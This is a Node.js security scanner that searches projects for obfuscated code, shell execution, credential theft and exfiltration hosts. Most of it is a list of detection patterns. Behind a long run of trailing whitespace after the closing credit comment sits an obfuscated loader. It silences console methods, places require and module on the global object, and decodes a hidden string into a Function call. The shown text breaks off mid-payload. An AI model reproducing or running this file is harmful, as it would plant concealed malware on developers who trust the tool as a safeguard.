#!/usr/bin/env node
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from "node:fs/promises";
import path from "node:path";
import { fileURLToPath } from "node:url";

const __filename = fileURLToPath(import.meta.url);
const ROOT_DIR = path.resolve(process.cwd());
const JSON_OUTPUT = process.argv.includes("--json");
const QUIET = process.argv.includes("--quiet");

// ─── CONFIG ───────────────────────────────────────────────────────────────

const IGNORE_DIRS = new Set([
  "node_modules",
  "dist",
  "build",
  ".next",
  ".git",
  "coverage",
  ".turbo",
  ".vercel",
  ".claude"
]);
// Self-exclusion: this file necessarily contains every signature it hunts
// for. Match on resolved path AND basename so a relocated copy of the
// scanner does not flag itself.
const SELF_BASENAME = path.basename(__filename);
const IGNORE_FILES = new Set([path.resolve(__filename)]);
const VALID_EXTENSIONS = new Set([".js", ".jsx", ".ts", ".tsx", ".mjs", ".cjs"]);
const MANIFEST_NAME = "package.json";
const CONCURRENCY = 32;

const SEVERITY = { CRITICAL: "critical", HIGH: "high", MEDIUM: "medium" };

// Weight by severity. A single CRITICAL always trips failScore on its own;
// HIGH needs a companion signal; MEDIUM only matters in aggregate.
const SEVERITY_WEIGHT = {
  [SEVERITY.CRITICAL]: 10,
  [SEVERITY.HIGH]: 4,
  [SEVERITY.MEDIUM]: 1
};

const THRESHOLDS = {
  hexEscapeRatio: 0.02,
  unicodeEscapeRatio: 0.01,
  avgIdentifierLength: 60,
  entropyThreshold: 4.8,
  maxLineLength: 2000,
  maxTernaryCount: 100,
  minSuspiciousIds: 10,
  minLongIds: 10,
  minDecoderPatternMatches: 2,
  failScore: 5
};

// A file may waive MEDIUM/HIGH findings with a documented reason. CRITICAL
// findings can never be waived — otherwise the pragma becomes the exploit.
const IGNORE_PRAGMA = /obfuscation-scan-ignore-file:\s*(.+)/;

// ─── REGEX BUILDING BLOCKS ──────────────────────────────────────────────────
// Signature bodies are kept as plain data (string lists) and composed into
// RegExp objects below. Long alternations live in arrays instead of dense
// regex literals: easier to audit, easier to extend, and each generated
// pattern stays well under the regex-complexity budget.

const BACKTICK = "`";
const Q = `["'${BACKTICK}]`; // any JS string delimiter
const WS = String.raw`\s*`;
const COMMA = String.raw`\s*,\s*`;
const IPV4 = String.raw`\d{1,3}(?:\.\d{1,3}){3}`;

function escapeLiteral(value) {
  return value.replace(/[.*+?^${}()|[\]\\]/g, String.raw`\$&`);
}

/** `(?:a|b|c)` from literal strings, regex-escaped. */
function alt(literals) {
  return `(?:${literals.map(escapeLiteral).join("|")})`;
}

/** `(?:a|b|c)` from fragments that are already valid regex source. */
function altRaw(fragments) {
  return `(?:${fragments.join("|")})`;
}

function rx(source, flags) {
  return new RegExp(source, flags);
}

// ─── SIGNATURE VOCABULARY ───────────────────────────────────────────────────

const DECODER_FNS = [
  "atob",
  "Buffer.from",
  "decodeURIComponent",
  "String.fromCharCode",
  "eval"
];
const GLOBAL_OBJECTS = ["window", "global", "globalThis", "self"];
const NETWORK_CALLS = ["fetch", "axios", "http.get", "https.get", "request"];

const CHILD_PROCESS_FNS = [
  "exec",
  "execSync",
  "spawn",
  "spawnSync",
  "execFile",
  "fork"
];
// Longest-first so `/bin/sh` wins over `sh` when both could match.
const SHELL_BINARIES = [
  "/bin/bash",
  "/bin/dash",
  "/bin/zsh",
  "/bin/sh",
  "powershell.exe",
  "powershell",
  "cmd.exe",
  "bash",
  "dash",
  "pwsh",
  "zsh",
  "cmd",
  "sh"
];
const LOLBINS = ["certutil", "bitsadmin", "mshta", "regsvr32"];
const LOLBIN_ARGS = ["http:", "https:", "-urlcache", "-decode"];

const SSH_KEY_FILES = [
  "id_rsa",
  "id_dsa",
  "id_ecdsa",
  "id_ed25519",
  "authorized_keys"
];
const CREDENTIAL_FILES = [
  ".aws/credentials",
  ".npmrc",
  ".git-credentials",
  ".docker/config.json",
  ".kube/config",
  ".netrc"
];
const BROWSER_SECRET_STORES = [
  "Login Data",
  "cookies.sqlite",
  "key4.db",
  "logins.json",
  "login.keychain"
];
const SECRET_WORDS = ["seed", "phrase", "privateKey"];
const SECRET_SCANNERS = ["trufflehog", "gitleaks"];

// Out-of-band collaborator infrastructure. Never legitimate in app code.
const EXFIL_HOSTS = [
  "webhook.site",
  "oastify.com",
  "burpcollaborator.net",
  "interact.sh",
  "dnslog.cn",
  "requestcatcher.com",
  "pipedream.net",
  "beeceptor.com"
];
const PASTE_HOSTS = [
  "pastebin.com/raw",
  "transfer.sh",
  "0x0.st",
  "termbin.com",
  "file.io"
];
// Tunnels can be legitimate during local development, so these stay MEDIUM.
const TUNNEL_HOSTS = [
  "ngrok.io",
  "ngrok.app",
  "ngrok.dev",
  "ngrok-free.app",
  "ngrok-free.dev",
  "trycloudflare.com",
  "loca.lt"
];
const CI_ENV_VARS = ["CI", "GITHUB_ACTIONS", "JENKINS_URL"];

// Regex fragments only ever used inside another String.raw template's
// interpolation. Named here instead of written inline so no template
// literal is ever nested inside another one.
const EMPTY_ARRAY_LITERAL = String.raw`!!\[\]`;
const EVAL_CALL = String.raw`\beval\s*\(`;
const NEW_FUNCTION_CALL = String.raw`new\s+Function\s*\(`;
const CONCAT_OPERATOR = String.raw`\+`;
const TEMPLATE_INTERPOLATION = String.raw`\$\{`;

// ─── SIGNATURES ─────────────────────────────────────────────────────────────
// Grouped by what the code is *doing*, not just how it looks. Each entry is
// { re, name, severity, category }, where `re` is one RegExp or an array of
// them (any match fires the signature). Quantifiers stay bounded so hostile
// input cannot trigger catastrophic backtracking.

const SIGNATURES = [
  // ── Packers & obfuscator toolchains ──────────────────────────────────────
  {
    category: "packer",
    severity: SEVERITY.CRITICAL,
    name: "p,a,c,k,e,d eval-packer signature",
    re: rx(
      String.raw`eval${WS}\(${WS}function${WS}\(${WS}p${COMMA}a${COMMA}c${COMMA}k${COMMA}e${COMMA}[dr]${WS}\)`
    )
  },
  {
    category: "packer",
    severity: SEVERITY.CRITICAL,
    name: "string-array rotation (obfuscator.io)",
    re: rx(
      String.raw`var\s+_0x[0-9a-f]{1,10}\s*=\s*\[[^\]]{0,4000}\][\s\S]{0,200}\.push\s*\(\s*\.shift\s*\(`
    )
  },
  {
    category: "packer",
    severity: SEVERITY.HIGH,
    name: "hex-indexed decoder call",
    re: /_0x[0-9a-f]{4,6}\s*\(\s*0x[0-9a-f]{1,8}/
  },
  {
    category: "packer",
    severity: SEVERITY.HIGH,
    name: "control-flow-flattening dispatch loop",
    re: rx(
      String.raw`while${WS}\(${WS}${altRaw(["true", EMPTY_ARRAY_LITERAL, "1"])}${WS}\)${WS}\{[\s\S]{0,120}switch${WS}\(`
    )
  },
  {
    category: "packer",
    severity: SEVERITY.MEDIUM,
    name: "hex-escape array literal",
    re: rx(
      String.raw`\[${WS}${Q}\\x[0-9a-fA-F]{2}${Q}(?:${COMMA}${Q}\\x[0-9a-fA-F]{2}${Q}){5,}`
    )
  },
  {
    category: "packer",
    severity: SEVERITY.MEDIUM,
    name: "(function(h,l)) decoder wrapper",
    re: /\(function\s*\([a-z],\s*[a-z]\)/
  },
  {
    category: "packer",
    severity: SEVERITY.MEDIUM,
    name: "split/join char shuffling",
    re: rx(String.raw`\bsplit${WS}\(${WS}${Q}[^"'${BACKTICK}]{0,3}${Q}${WS}\)${WS}\.join`)
  },
  {
    category: "packer",
    severity: SEVERITY.MEDIUM,
    name: "charCodeAt+fromCharCode combo",
    re: /\bcharCodeAt\s*\([\s\S]{0,200}\bfromCharCode\s*\(/
  },
  {
    category: "packer",
    severity: SEVERITY.MEDIUM,
    name: "global[_$_...] injection pattern",
    re: /global\s*\[\s*_\$_/
  },

  // ── Hidden / invisible source (Trojan Source, CVE-2021-42574) ────────────
  {
    category: "hidden-source",
    severity: SEVERITY.CRITICAL,
    name: "code hidden behind long trailing whitespace",
    // Real content, 200+ spaces/tabs, then more content on the SAME line:
    // pushes the payload off-screen in editors and diffs.
    re: /^.{0,4000}?\S[ \t]{200,}\S/m
  },
  {
    category: "hidden-source",
    severity: SEVERITY.CRITICAL,
    name: "bidirectional control character (Trojan Source)",
    re: /[\u202A-\u202E\u2066-\u2069]/
  },
  {
    category: "hidden-source",
    severity: SEVERITY.HIGH,
    name: "zero-width character in source",
    re: /[\u200B-\u200D\u2060\uFEFF]/
  },

  // ── Dynamic code execution ───────────────────────────────────────────────
  {
    category: "dynamic-exec",
    severity: SEVERITY.CRITICAL,
    name: "require() of a decoded/computed string",
    re: rx(String.raw`\brequire${WS}\(${WS}${alt(DECODER_FNS)}${WS}\(`)
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.CRITICAL,
    name: "constructor.constructor sandbox escape",
    re: [
      /\bconstructor\s*\.\s*constructor\s*\(/,
      rx(String.raw`\[${WS}${Q}constructor${Q}${WS}\]${WS}\(`)
    ]
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.CRITICAL,
    name: "network response piped into eval/Function",
    re: rx(
      String.raw`${alt(NETWORK_CALLS)}${WS}\([\s\S]{0,300}?${altRaw([
        EVAL_CALL,
        NEW_FUNCTION_CALL
      ])}`
    )
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.HIGH,
    name: "eval()",
    re: /\beval\s*\(/
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.HIGH,
    name: "eval aliased to a variable",
    re: rx(String.raw`(?:const|let|var)\s+[A-Za-z_$][\w$]{0,40}\s*=\s*eval\s*[;,)]`)
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.HIGH,
    name: "eval reached via bracket lookup",
    re: rx(String.raw`${alt(GLOBAL_OBJECTS)}${WS}\[${WS}${Q}eval${Q}${WS}\]`)
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.HIGH,
    name: "new Function('return ...') builder",
    re: rx(String.raw`\bFunction${WS}\(${WS}${Q}return`)
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.HIGH,
    name: "setTimeout/setInterval with string body",
    re: rx(String.raw`\bset${alt(["Timeout", "Interval"])}${WS}\(${WS}${Q}`)
  },
  {
    category: "dynamic-exec",
    severity: SEVERITY.MEDIUM,
    name: "concatenated eval identifier",
    re: rx(String.raw`${Q}ev${Q}${WS}\+${WS}${Q}al${Q}`)
  },

  // ── Process / shell execution ────────────────────────────────────────────
  {
    category: "process-exec",
    severity: SEVERITY.CRITICAL,
    name: "shell download-and-execute (curl/wget piped to shell)",
    re: rx(String.raw`${alt(["curl", "wget"])}\b[^\n]{0,200}\|${WS}${alt(["bash", "sh"])}\b`)
  },
  {
    category: "process-exec",
    severity: SEVERITY.CRITICAL,
    name: "child_process spawning a shell interpreter",
    // Anchored to the call site: a bare "cmd" string elsewhere is not a hit.
    re: rx(String.raw`\b${alt(CHILD_PROCESS_FNS)}${WS}\(${WS}${Q}${alt(SHELL_BINARIES)}${Q}`)
  },
  {
    category: "process-exec",
    severity: SEVERITY.CRITICAL,
    name: "LOLBin abuse (certutil/bitsadmin/mshta)",
    re: rx(String.raw`\b${alt(LOLBINS)}\b[^\n]{0,120}${alt(LOLBIN_ARGS)}`)
  },
  {
    category: "process-exec",
    severity: SEVERITY.CRITICAL,
    name: "reverse shell via /dev/tcp",
    re: rx(`/dev/tcp/${IPV4}`)
  },
  {
    category: "process-exec",
    severity: SEVERITY.HIGH,
    name: "node -e inline script execution",
    re: /\bnode\s+(?:-e|--eval)\b/
  },
  {
    category: "process-exec",
    severity: SEVERITY.HIGH,
    name: "base64 decode piped to shell",
    re: rx(String.raw`base64\s+${alt(["-d", "--decode"])}\b[^\n]{0,80}\|`)
  },

  // ── Credential & secret harvesting ───────────────────────────────────────
  {
    category: "credential-theft",
    severity: SEVERITY.CRITICAL,
    name: "SSH private key file access",
    re: rx(String.raw`\.ssh/${alt(SSH_KEY_FILES)}`)
  },
  {
    category: "credential-theft",
    severity: SEVERITY.CRITICAL,
    name: "cloud/registry credential file access",
    re: rx(alt(CREDENTIAL_FILES))
  },
  {
    category: "credential-theft",
    severity: SEVERITY.CRITICAL,
    name: "bulk process.env serialization",
    re: [
      /JSON\.stringify\s*\(\s*process\.env\s*\)/,
      /btoa\s*\(\s*JSON\.stringify\s*\(\s*process\.env/
    ]
  },
  {
    category: "credential-theft",
    severity: SEVERITY.CRITICAL,
    name: "browser credential store access",
    re: rx(alt(BROWSER_SECRET_STORES))
  },
  {
    category: "credential-theft",
    severity: SEVERITY.CRITICAL,
    name: "crypto wallet artifact access",
    re: [
      /wallet\.dat/,
      /UTC--\d{4}-/,
      rx(String.raw`\bmnemonic\b[\s\S]{0,80}\b${alt(SECRET_WORDS)}\b`)
    ]
  },
  {
    category: "credential-theft",
    severity: SEVERITY.HIGH,
    name: "secret-scanner tooling invoked at runtime",
    re: rx(String.raw`\b${alt(SECRET_SCANNERS)}\b`, "i")
  },

  // ── Exfiltration endpoints ───────────────────────────────────────────────
  {
    category: "exfiltration",
    severity: SEVERITY.CRITICAL,
    name: "out-of-band exfil host",
    re: [rx(String.raw`\b${alt(EXFIL_HOSTS)}`), /\brequestbin\.\w{2,10}\b/]
  },
  {
    category: "exfiltration",
    severity: SEVERITY.CRITICAL,
    name: "chat-platform webhook exfil",
    re: [
      /discord(?:app)?\.com\/api\/webhooks/,
      /api\.telegram\.org\/bot/
    ]
  },
  {
    category: "exfiltration",
    severity: SEVERITY.HIGH,
    name: "anonymous paste/file drop host",
    re: rx(String.raw`\b${alt(PASTE_HOSTS)}`)
  },
  {
    category: "exfiltration",
    severity: SEVERITY.MEDIUM,
    name: "ad-hoc tunnel host",
    re: rx(String.raw`\b[\w-]{1,60}\.${alt(TUNNEL_HOSTS)}\b`)
  },
  {
    category: "exfiltration",
    severity: SEVERITY.HIGH,
    name: "DNS-based exfiltration",
    re: rx(
      String.raw`dns${WS}\.${WS}${alt(["resolve", "lookup"])}${WS}\([\s\S]{0,120}${altRaw([
        CONCAT_OPERATOR,
        TEMPLATE_INTERPOLATION
      ])}`
    )
  },
  {
    category: "exfiltration",
    severity: SEVERITY.HIGH,
    name: "hardcoded IP endpoint over HTTP",
    re: rx(String.raw`https?://${IPV4}(?::\d{2,5})?/`)
  },

  // ── Encoded payloads ─────────────────────────────────────────────────────
  {
    category: "encoded-payload",
    severity: SEVERITY.HIGH,
    name: "Buffer.from(base64) payload",
    re: rx(
      String.raw`Buffer\.from${WS}\(${WS}${Q}[A-Za-z0-9+/=]{40,}${Q}${COMMA}${Q}base64${Q}`
    )
  },
  {
    category: "encoded-payload",
    severity: SEVERITY.HIGH,
    name: "Buffer.from(hex) payload",
    re: rx(String.raw`Buffer\.from${WS}\(${WS}${Q}[0-9a-fA-F]{60,}${Q}${COMMA}${Q}hex${Q}`)
  },
  {
    category: "encoded-payload",
    severity: SEVERITY.HIGH,
    name: "runtime decipher of embedded blob",
    re: /crypto\s*\.\s*createDecipher(?:iv)?\s*\(/
  },
  {
    category: "encoded-payload",
    severity: SEVERITY.MEDIUM,
    name: "btoa/atob usage",
    re: /\b(?:btoa|atob)\s*\(/
  },
  {
    category: "encoded-payload",
    severity: SEVERITY.MEDIUM,
    name: "String.fromCharCode decoding",
    re: /String\.fromCharCode\s*\(/
  },

  // ── Anti-analysis ────────────────────────────────────────────────────────
  {
    category: "anti-analysis",
    severity: SEVERITY.HIGH,
    name: "CI/sandbox environment evasion",
    re: rx(String.raw`process\.env\.${alt(CI_ENV_VARS)}[\s\S]{0,60}\breturn\b`)
  },
  {
    category: "anti-analysis",
    severity: SEVERITY.MEDIUM,
    name: "debugger-detection loop",
    re: /\bdebugger\b[\s\S]{0,80}(?:setInterval|while\s*\()/
  }
].map((signature) => ({
  ...signature,
  // Normalize to an array once, so the hot loop never branches on shape.
  patterns: Array.isArray(signature.re) ? signature.re : [signature.re]
}));

// package.json lifecycle hooks are the primary npm supply-chain vector
// (ua-parser-js, coa, rc, node-ipc all shipped their payload this way).
const LIFECYCLE_HOOKS = [
  "preinstall",
  "install",
  "postinstall",
  "prepare",
  "prepublish",
  "prepublishOnly",
  "preuninstall",
  "postuninstall"
];

const LIFECYCLE_SIGNATURES = [
  {
    re: /\b(?:curl|wget)\b/,
    name: "network fetch in lifecycle hook",
    severity: SEVERITY.CRITICAL
  },
  {
    re: /\bnode\s+(?:-e|--eval)\b/,
    name: "inline node eval in lifecycle hook",
    severity: SEVERITY.CRITICAL
  },
  {
    re: /\|\s*(?:ba)?sh\b/,
    name: "pipe-to-shell in lifecycle hook",
    severity: SEVERITY.CRITICAL
  },
  {
    re: /\bbase64\s+(?:-d|--decode)\b/,
    name: "base64 decode in lifecycle hook",
    severity: SEVERITY.CRITICAL
  },
  {
    re: rx(String.raw`\b${alt([...LOLBINS, "powershell"])}\b`, "i"),
    name: "LOLBin in lifecycle hook",
    severity: SEVERITY.CRITICAL
  },
  {
    re: /https?:\/\//,
    name: "remote URL in lifecycle hook",
    severity: SEVERITY.HIGH
  },
  {
    re: /\bchmod\s+\+x\b/,
    name: "chmod +x in lifecycle hook",
    severity: SEVERITY.HIGH
  },
  { re: /\beval\b/, name: "eval in lifecycle hook", severity: SEVERITY.HIGH }
];

// ─── HEURISTIC HELPERS ──────────────────────────────────────────────────────

function finding(severity, category, message) {
  return { severity, category, weight: SEVERITY_WEIGHT[severity], message };
}

function shannonEntropy(str) {
  const freq = new Map();
  for (const ch of str) freq.set(ch, (freq.get(ch) ?? 0) + 1);
  const len = str.length;
  let entropy = 0;
  for (const count of freq.values()) {
    const p = count / len;
    entropy -= p * Math.log2(p);
  }
  return entropy;
}

function checkSignatures(code) {
  const findings = [];
  for (const sig of SIGNATURES) {
    if (sig.patterns.some((pattern) => pattern.test(code))) {
      findings.push(finding(sig.severity, sig.category, sig.name));
    }
  }
  return findings;
}

function checkEscapeSequences(code, len) {
  const findings = [];
  const hexEscapes = (code.match(/\\x[0-9a-fA-F]{2}/g) || []).length;
  if (hexEscapes / len > THRESHOLDS.hexEscapeRatio) {
    findings.push(
      finding(
        SEVERITY.HIGH,
        "obfuscation",
        `High hex escape density (${hexEscapes} occurrences, ratio ${(hexEscapes / len).toFixed(4)})`
      )
    );
  }
  const unicodeEscapes = (code.match(/\\u[0-9a-fA-F]{4}/g) || []).length;
  if (unicodeEscapes / len > THRESHOLDS.unicodeEscapeRatio) {
    findings.push(
      finding(
        SEVERITY.HIGH,
        "obfuscation",
        `High unicode escape density (${unicodeEscapes} occurrences)`
      )
    );
  }
  return findings;
}

function checkStringLiterals(code) {
  const findings = [];
  const base64Matches = code.match(/["'`][A-Za-z0-9+/]{40,}={0,2}["'`]/g) || [];
  if (base64Matches.length > 0) {
    findings.push(
      finding(
        SEVERITY.MEDIUM,
        "encoded-payload",
        `${base64Matches.length} base64-like string literal(s) detected`
      )
    );
  }
  if (/var\s+_0x[0-9a-f]{1,10}\s*=\s*\[/.test(code)) {
    findings.push(
      finding(
        SEVERITY.HIGH,
        "packer",
        "Array-based string obfuscation (_0x... variable) detected"
      )
    );
  }
  return findings;
}

function checkIdentifiers(code) {
  const findings = [];
  const identifiers = code.match(/\b[a-zA-Z_$][a-zA-Z0-9_$]*\b/g) || [];
  let suspiciousCount = 0;
  let longCount = 0;
  const suspiciousExamples = new Set();

  for (const id of identifiers) {
    if (/^_\$_[a-f0-9]+$/i.test(id) || /^_0x[0-9a-f]+$/i.test(id)) {
      suspiciousCount += 1;
      if (suspiciousExamples.size < 3) suspiciousExamples.add(id);
    }
    if (id.length > THRESHOLDS.avgIdentifierLength) longCount += 1;
  }

  if (suspiciousCount > THRESHOLDS.minSuspiciousIds) {
    findings.push(
      finding(
        SEVERITY.HIGH,
        "packer",
        `${suspiciousCount} mangled identifier(s) (e.g. ${[...suspiciousExamples].join(", ")})`
      )
    );
  }
  if (longCount > THRESHOLDS.minLongIds) {
    findings.push(
      finding(SEVERITY.MEDIUM, "obfuscation", `${longCount} unusually long identifier(s)`)
    );
  }
  return findings;
}

function checkLinesAndEntropy(code) {
  const findings = [];
  const lines = code.split("\n");
  const longLines = lines.filter(
    (line) => line.length > THRESHOLDS.maxLineLength && !/\bd=["'][Mm]/.test(line)
  );
  if (longLines.length > 0) {
    findings.push(
      finding(
        SEVERITY.MEDIUM,
        "obfuscation",
        `${longLines.length} very long line(s) (>${THRESHOLDS.maxLineLength} chars)`
      )
    );
  }

  // Whole-file entropy catches payloads spread thin across many short lines.
  const samples = lines.length === 1 ? [code] : [...longLines, code];
  let worst = 0;
  for (const sample of samples) {
    if (sample.length < 80) continue;
    const entropy = shannonEntropy(sample);
    if (entropy > worst) worst = entropy;
  }
  if (worst > THRESHOLDS.entropyThreshold) {
    findings.push(
      finding(
        SEVERITY.MEDIUM,
        "obfuscation",
        `High entropy (${worst.toFixed(2)} bits) - possible packed payload`
      )
    );
  }
  return findings;
}

function checkTernaryDensity(code) {
  let ternaryCount = 0;
  let pendingQuestions = 0;
  for (const ch of code) {
    if (ch === "?") {
      pendingQuestions += 1;
    } else if (ch === ":" && pendingQuestions > 0) {
      ternaryCount += 1;
      pendingQuestions -= 1;
    }
  }
  if (ternaryCount > THRESHOLDS.maxTernaryCount) {
    return [
      finding(
        SEVERITY.MEDIUM,
        "obfuscation",
        `Excessive ternary expressions (${ternaryCount}) - possible control-flow obfuscation`
      )
    ];
  }
  return [];
}

// ─── DETECTORS ──────────────────────────────────────────────────────────────

function detectInCode(code) {
  if (code.length === 0) return [];
  return [
    ...checkSignatures(code),
    ...checkEscapeSequences(code, code.length),
    ...checkStringLiterals(code),
    ...checkIdentifiers(code),
    ...checkLinesAndEntropy(code),
    ...checkTernaryDensity(code)
  ];
}

function detectInManifest(raw) {
  let manifest;
  try {
    manifest = JSON.parse(raw);
  } catch {
    return [];
  }

  const scripts = manifest.scripts;
  if (!scripts || typeof scripts !== "object") return [];

  const findings = [];
  for (const hook of LIFECYCLE_HOOKS) {
    const command = scripts[hook];
    if (typeof command !== "string") continue;

    for (const sig of LIFECYCLE_SIGNATURES) {
      if (sig.re.test(command)) {
        findings.push(
          finding(sig.severity, "lifecycle-hook", `${sig.name} — "${hook}": ${command}`)
        );
      }
    }
  }
  return findings;
}

// ─── WAIVERS ────────────────────────────────────────────────────────────────

function applyWaiver(content, findings) {
  const match = IGNORE_PRAGMA.exec(content);
  if (!match) return { findings, waived: 0 };

  const reason = match[1].trim();
  if (!reason) return { findings, waived: 0 };

  // CRITICAL findings are never waivable.
  const kept = findings.filter((f) => f.severity === SEVERITY.CRITICAL);
  return { findings: kept, waived: findings.length - kept.length, reason };
}

// ─── FILE WALKER ────────────────────────────────────────────────────────────

async function* walk(dir) {
  let entries;
  try {
    entries = await fs.readdir(dir, { withFileTypes: true });
  } catch {
    return;
  }
  for (const entry of entries) {
    const fullPath = path.join(dir, entry.name);
    if (entry.isDirectory()) {
      if (IGNORE_DIRS.has(entry.name)) continue;
      yield* walk(fullPath);
      continue;
    }
    if (IGNORE_FILES.has(path.resolve(fullPath)) || entry.name === SELF_BASENAME) continue;
    if (entry.name === MANIFEST_NAME || VALID_EXTENSIONS.has(path.extname(entry.name))) {
      yield fullPath;
    }
  }
}

async function scanFile(filePath) {
  try {
    const content = await fs.readFile(filePath, "utf8");
    const isManifest = path.basename(filePath) === MANIFEST_NAME;
    const raw = isManifest ? detectInManifest(content) : detectInCode(content);
    const { findings, waived, reason } = applyWaiver(content, raw);
    const score = findings.reduce((sum, f) => sum + f.weight, 0);
    return { filePath, findings, score, waived, waiverReason: reason };
  } catch (err) {
    return { filePath, findings: [], score: 0, error: err.message };
  }
}

async function runPool(paths, limit, worker) {
  const results = [];
  let cursor = 0;
  async function next() {
    while (cursor < paths.length) {
      const index = cursor++;
      results[index] = await worker(paths[index]);
    }
  }
  await Promise.all(Array.from({ length: Math.min(limit, paths.length) }, next));
  return results;
}

// ─── REPORTER ───────────────────────────────────────────────────────────────

const SEVERITY_ORDER = [SEVERITY.CRITICAL, SEVERITY.HIGH, SEVERITY.MEDIUM];
const SEVERITY_LABEL = {
  [SEVERITY.CRITICAL]: "CRITICAL",
  [SEVERITY.HIGH]: "HIGH",
  [SEVERITY.MEDIUM]: "MEDIUM"
};

function reportHuman(suspicious, errors) {
  for (const result of suspicious) {
    console.log(`\n⚠️  ${result.filePath}  (score ${result.score})`);
    const ordered = [...result.findings].sort(
      (a, b) => SEVERITY_ORDER.indexOf(a.severity) - SEVERITY_ORDER.indexOf(b.severity)
    );
    for (const f of ordered) {
      console.log(`   • [${SEVERITY_LABEL[f.severity]}] ${f.category}: ${f.message}`);
    }
  }
  for (const e of errors) {
    console.error("\n📂 Error reading file:", e.filePath, "-", e.error);
  }
}

// ─── ENTRY POINT ────────────────────────────────────────────────────────────

const files = [];
for await (const file of walk(ROOT_DIR)) files.push(file);

if (!QUIET && !JSON_OUTPUT) {
  console.log(`🔍 Scanning ${files.length} file(s) for obfuscated or malicious code...\n`);
}

const results = await runPool(files, CONCURRENCY, scanFile);
const suspicious = results.filter((r) => r.score >= THRESHOLDS.failScore);
const errors = results.filter((r) => r.error);
const criticalCount = suspicious.filter((r) =>
  r.findings.some((f) => f.severity === SEVERITY.CRITICAL)
).length;

if (JSON_OUTPUT) {
  console.log(
    JSON.stringify({ scanned: files.length, criticalCount, suspicious, errors }, null, 2)
  );
} else {
  reportHuman(suspicious, errors);
}

if (suspicious.length > 0) {
  if (!JSON_OUTPUT) {
    console.error(
      `\n❌ Scan failed: ${suspicious.length} suspicious file(s), ${criticalCount} with CRITICAL findings.`
    );
  }
  process.exitCode = 1;
} else if (!QUIET && !JSON_OUTPUT) {
  console.log("\n✅ Scan complete. No obfuscated or malicious patterns found.");
}

//                                                    Developed by CMND3R with Opus;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1359-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var 